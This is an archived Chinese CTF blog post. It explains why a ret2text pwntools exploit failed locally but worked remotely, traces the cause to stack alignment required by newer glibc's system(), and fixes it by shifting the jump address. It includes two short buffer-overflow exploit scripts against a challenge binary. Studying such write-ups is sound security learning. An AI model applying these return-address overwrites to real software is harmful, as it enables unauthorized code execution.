---
title: exp本地不通远程通的问题
author: nyyyddddn
blog_name: nyyyddddn
blog_url: https://nyyyddddn.github.io/
source_url: https://nyyyddddn.github.io/2023/09/26/exp%E6%9C%AC%E5%9C%B0%E4%B8%8D%E9%80%9A%E8%BF%9C%E7%A8%8B%E9%80%9A%E7%9A%84%E9%97%AE%E9%A2%98
published_at: '2023-09-26'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: '今天看一个ret2text的题目的时候，遇到了exp本地不通，远程通的奇怪问题，题目是这样的 有个backdoor函数是这样的 exp是这样的 from pwn import * # p=remote("1.container.jingsai.apicon.cn",30509)
  elf ='
license: 版权归原作者所有
content_hash: sha256:4b0a67ac4e8dd2382563d81e88971472f1acd0cf2ce67b01bd2ceaefe33727be
---

> **原文标题**：exp本地不通远程通的问题
> **作者 / 博客**：nyyyddddn（[nyyyddddn](https://nyyyddddn.github.io/)）
> **原文链接**：<https://nyyyddddn.github.io/2023/09/26/exp%E6%9C%AC%E5%9C%B0%E4%B8%8D%E9%80%9A%E8%BF%9C%E7%A8%8B%E9%80%9A%E7%9A%84%E9%97%AE%E9%A2%98>
> **发布日期**：2023-09-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

今天看一个ret2text的题目的时候，遇到了exp本地不通，远程通的奇怪问题，题目是这样的

![](./images/01.png)

有个backdoor函数是这样的

![](./images/02.webp)

exp是这样的

```python
from pwn import *
# p=remote("1.container.jingsai.apicon.cn",30509)
elf = context.binary = ELF('./Intruduce')
p = process()
context.log_level='debug'
payload=b'a'* (32 + 8)
backd00r=0x4011B6
payload+=p64(backd00r)
s=p.recvline() ; print(s)
print(s)
char=p.recv(1)
print(char)
p.sendline(payload)
p.interactive()
```

gdb调试了一下发现在call system的时候卡在了这个xmm寄存器里

![](./images/03.webp)

搜索了一下，在这里找到了解决方法 <https://blog.csdn.net/fjh1997/article/details/107695261>

发现是glibc >= 2.27的时候 system函数里面会调用xmm寄存器，xmm寄存器要求16字节对齐，远程的环境应该是<2.27的所以可以直接打通，然后我本地的glibc版本是2.35的，所以会因为xmm寄存器内存对齐的原因导致exp打不通，只需要少push一个地址，内存就对齐了

![](./images/04.png)

一开始我是用4011B6这个地址，后面换成了4011BB就对齐了，然后本地就通了

```python
from pwn import *
# p=remote("1.container.jingsai.apicon.cn",30509)
elf = context.binary = ELF('./Intruduce')
p = process()
context.log_level='debug'
payload=b'a'* (32 + 8)
backd00r=0x4011BB # old address 4011B6
payload+=p64(backd00r)
s=p.recvline() ; print(s)
print(s)
char=p.recv(1)
print(char)
p.sendline(payload)
p.interactive()
```

Ciallo～(∠・ω< )⌒★
